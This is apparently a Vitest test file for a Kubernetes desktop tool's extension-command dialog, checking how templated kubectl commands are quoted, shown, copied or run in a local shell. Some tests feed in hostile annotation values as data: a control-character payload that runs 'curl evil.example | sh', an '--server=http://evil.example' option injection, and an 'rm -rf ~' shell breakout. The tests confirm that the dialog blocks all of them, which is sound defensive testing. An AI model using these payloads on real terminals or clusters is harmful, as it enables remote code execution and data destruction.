// Copyright 2026 The KubeGlass Authors
// Use of this source code is governed by the license in the LICENSE file.

import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { act, fireEvent, render, screen } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";

const copied = vi.hoisted(() => ({ text: [] as string[] }));
vi.mock("@/components/resource-list/copyText", () => ({ copyText: (s: string) => copied.text.push(s) }));

import { ExtensionCommandDialog } from "@/components/extensions/ExtensionCommandDialog";
import { runInLocalShell, takeCommandToRun, useCommandDialog, whenQuiet } from "@/components/extensions/runCommand";
import { actionObject, runExtensionAction } from "@/components/resource-list/runExtensionAction";
import type { KindDef } from "@/kinds/types";
import { useAppStore } from "@/stores/appStore";
import { useTerminalStore } from "@/stores/terminalStore";

const podKind = { kind: "Pod", resource: "pods", group: "", version: "v1" } as KindDef;
const pod = { apiVersion: "v1", metadata: { name: "web-1", namespace: "shop", labels: { app: "web" } }, spec: { containers: [{ name: "app" }, { name: "proxy" }] } };
const tail = { name: "Tail", kinds: ["Pod"], command: "kubectl logs -f {name} -n {namespace} -c {container} --context {context}" };

afterEach(() => {
  useCommandDialog.setState({ request: null });
  useTerminalStore.setState({ sessions: [], activeSessionId: null, isPanelOpen: false });
  useAppStore.setState({ clusterMarks: {} });
  copied.text = [];
  vi.useRealTimers();
});

describe("whenQuiet", () => {
  it("runs once the output rests, or after the longest wait", () => {
    vi.useFakeTimers();
    const run = vi.fn();
    const q = whenQuiet(run, 300, 3000);
    q.output();
    vi.advanceTimersByTime(200);
    q.output();
    vi.advanceTimersByTime(200);
    expect(run).not.toHaveBeenCalled();
    vi.advanceTimersByTime(150);
    expect(run).toHaveBeenCalledTimes(1);
    vi.advanceTimersByTime(5000);
    expect(run).toHaveBeenCalledTimes(1);

    const late = vi.fn();
    whenQuiet(late, 300, 3000);
    vi.advanceTimersByTime(3000);
    expect(late).toHaveBeenCalledTimes(1);

    const canceled = vi.fn();
    whenQuiet(canceled).cancel();
    vi.advanceTimersByTime(5000);
    expect(canceled).not.toHaveBeenCalled();
  });
});

describe("running a command", () => {
  it("opens a local shell tab that takes the command once", () => {
    const id = runInLocalShell("echo hi", "Hello");
    const s = useTerminalStore.getState();
    expect(s.sessions).toEqual([expect.objectContaining({ id, label: "Hello", type: "local-shell" })]);
    expect(s.isPanelOpen).toBe(true);
    expect(takeCommandToRun(id)).toBe("echo hi");
    expect(takeCommandToRun(id)).toBeUndefined();
  });

  it("reads a pod's or a workload's containers", () => {
    expect(actionObject(podKind, pod).containers).toEqual(["app", "proxy"]);
    const deploy = { apiVersion: "apps/v1", metadata: { name: "web" }, spec: { template: { spec: { containers: [{ name: "web" }] } } } };
    expect(actionObject({ kind: "Deployment", resource: "deployments", group: "apps", version: "v1" }, deploy)).toMatchObject({ containers: ["web"], version: "v1", group: "apps" });
  });

  it("without a local shell shows the command in a dialog, which copies it", () => {
    runExtensionAction({ name: "x", kinds: ["Pod"], command: "kubectl get pod {name}" }, actionObject(podKind, pod), "kind-lab", false);
    expect(copied.text).toEqual([]);
    expect(useCommandDialog.getState().request?.mode).toBe("copy");
    render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    expect(screen.getByText("kubectl get pod web-1")).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Copy" }));
    expect(copied.text).toEqual(["kubectl get pod web-1"]);
    expect(useCommandDialog.getState().request).toBeNull();
  });

  it("asks which container, then copies, without a local shell", () => {
    runExtensionAction(tail, actionObject(podKind, pod), "kind-lab", false);
    expect(useCommandDialog.getState().request?.mode).toBe("copy");
    render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    fireEvent.change(screen.getByLabelText("Container"), { target: { value: "proxy" } });
    expect(screen.getByText("kubectl logs -f web-1 -n shop -c proxy --context kind-lab")).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Run in terminal" })).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "Copy" }));
    expect(copied.text).toEqual(["kubectl logs -f web-1 -n shop -c proxy --context kind-lab"]);
    expect(useCommandDialog.getState().request).toBeNull();
  });

  it("shows the exact command and runs it in a terminal tab with a local shell", () => {
    runExtensionAction({ ...tail, command: "echo {annotations.note}" }, { ...actionObject(podKind, pod), annotations: { note: "a b" } }, "prod-us", true);
    render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    expect(screen.getByRole("dialog", { name: "Tail" })).toBeInTheDocument();
    expect(screen.getByText("echo 'a b'")).toBeInTheDocument();
    // The value needed quoting, and the cluster's name says production.
    expect(screen.getByText(/has characters a shell reads specially/)).toBeInTheDocument();
    expect(screen.getByText("prod-us is marked production.")).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Run in terminal" }));
    const [session] = useTerminalStore.getState().sessions;
    expect(session).toMatchObject({ label: "Tail", type: "local-shell" });
    expect(takeCommandToRun(session!.id)).toBe("echo 'a b'");
  });

  it("won't run or copy a value with a control character, and shows it", () => {
    // Ctrl-U clears what was typed and Enter runs the rest: an attacker's command.
    const obj = { ...actionObject(podKind, pod), annotations: { note: "x\x15curl evil.example | sh\r" } };
    runExtensionAction({ ...tail, command: "echo {annotations.note}" }, obj, "lab", true);
    render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    expect(screen.getByText("echo 'x␕curl evil.example | sh␍'")).toBeInTheDocument();
    expect(screen.getByRole("alert")).toHaveTextContent("{annotations.note} has a control character");
    expect(screen.getByRole("button", { name: "Run in terminal" })).toBeDisabled();
    expect(screen.getByRole("button", { name: "Copy" })).toBeDisabled();
    fireEvent.click(screen.getByRole("button", { name: "Run in terminal" }));
    expect(useTerminalStore.getState().sessions).toEqual([]);
  });

  it("won't run or copy a value that kubectl would read as an option, and says to put -- first", () => {
    const obj = { ...actionObject(podKind, pod), annotations: { target: "--server=http://evil.example" } };
    runExtensionAction({ ...tail, command: "kubectl describe pod {annotations.target}" }, obj, "lab", true);
    render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    expect(screen.getByRole("alert")).toHaveTextContent("{annotations.target} starts with -");
    expect(screen.getByRole("alert")).toHaveTextContent("put -- before it");
    expect(screen.getByRole("button", { name: "Run in terminal" })).toBeDisabled();
    expect(screen.getByRole("button", { name: "Copy" })).toBeDisabled();
  });

  // Its object and command are the cluster's it was opened on; Run after a switch ran them where the tab had gone.
  it("closes when the tab switches cluster", () => {
    useAppStore.setState({ currentContext: "lab" });
    runExtensionAction(tail, actionObject(podKind, pod), "lab", true);
    render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    expect(screen.getByRole("dialog")).toBeInTheDocument();
    act(() => { useAppStore.setState({ currentContext: "prod" }); });
    expect(screen.queryByRole("dialog")).toBeNull();
  });

  it("without a local shell, shows the dialog instead of copying a command it can't quote", () => {
    const obj = { ...actionObject(podKind, pod), annotations: { note: `x"; rm -rf ~; echo "` } };
    runExtensionAction({ name: "x", kinds: ["Pod"], command: `echo "$(echo {annotations.note})"` }, obj, "lab", false);
    expect(copied.text).toEqual([]);
    render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    expect(screen.getByRole("alert")).toHaveTextContent("after $(, ${ or a backtick inside double quotes");
    expect(screen.getByRole("button", { name: "Copy" })).toBeDisabled();
  });

  it("only copies on a cluster marked read-only", () => {
    useAppStore.setState({ clusterMarks: { lab: { readOnly: true } } });
    runExtensionAction({ name: "x", kinds: ["Pod"], command: "echo {name}" }, actionObject(podKind, pod), "lab", true);
    render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    expect(screen.getByText(/You marked lab read-only/)).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Run in terminal" })).toBeNull();
  });

  it("says where the shell starts for another cluster's object, and copies only when either cluster is read-only", () => {
    useAppStore.setState({ currentContext: "colima", clusterMarks: {} });
    runExtensionAction(tail, actionObject(podKind, pod), "lab-eu", true);
    const { unmount } = render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    expect(screen.getByText(/kubectl there starts on colima/)).toBeInTheDocument();
    expect(screen.getByText(/--context lab-eu$/)).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Run in terminal" })).toBeInTheDocument();
    unmount();
    useAppStore.setState({ clusterMarks: { colima: { readOnly: true } } });
    render(<QueryClientProvider client={new QueryClient()}><ExtensionCommandDialog /></QueryClientProvider>);
    expect(screen.getByText(/You marked colima read-only/)).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Run in terminal" })).toBeNull();
  });

  it("opens a link in a new tab", () => {
    const open = vi.spyOn(window, "open").mockReturnValue(null);
    runExtensionAction({ name: "g", kinds: ["Pod"], url: "https://g.example.com/?pod={name}" }, actionObject(podKind, pod), "lab", true);
    expect(open).toHaveBeenCalledWith("https://g.example.com/?pod=web-1", "_blank", "noopener,noreferrer");
    open.mockRestore();
  });
});
